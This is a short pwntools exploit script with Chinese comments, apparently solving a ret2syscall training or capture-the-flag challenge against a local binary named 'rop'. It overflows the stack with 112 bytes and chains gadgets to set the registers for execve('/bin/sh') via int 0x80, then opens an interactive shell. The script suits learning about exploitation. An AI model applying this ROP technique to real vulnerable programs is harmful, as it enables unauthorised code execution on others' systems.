from pwn import *

# 启动程序
sh = process('./rop')

# 从 ROPgadget 找到的地址
pop_eax_ret = 0x080bb196
pop_edx_ecx_ebx_ret = 0x0806eb90
int_0x80 = 0x08049421
binsh_addr = 0x080be408

# 使用 pwntools 的 flat 函数按顺序平铺构造 ROP 链
payload = flat(
    b'A' * 112,           # 1. 填充垃圾数据，覆盖到返回地址
    pop_eax_ret,          # 2. 弹出栈顶的值到 eax，然后 ret
    0xb,                  #    eax（execve的系统调用号 11）

    pop_edx_ecx_ebx_ret,  # 3. 连续弹出三个值到 edx, ecx, ebx，然后 ret
    0,                    #    edx:0
    0,                    #    ecx:0
    binsh_addr,           #    ebx:/bin/sh

    int_0x80              # 4. 触发系统调用，拿 shell
)

# 发送 payload
sh.sendline(payload)
# 交互
sh.interactive()
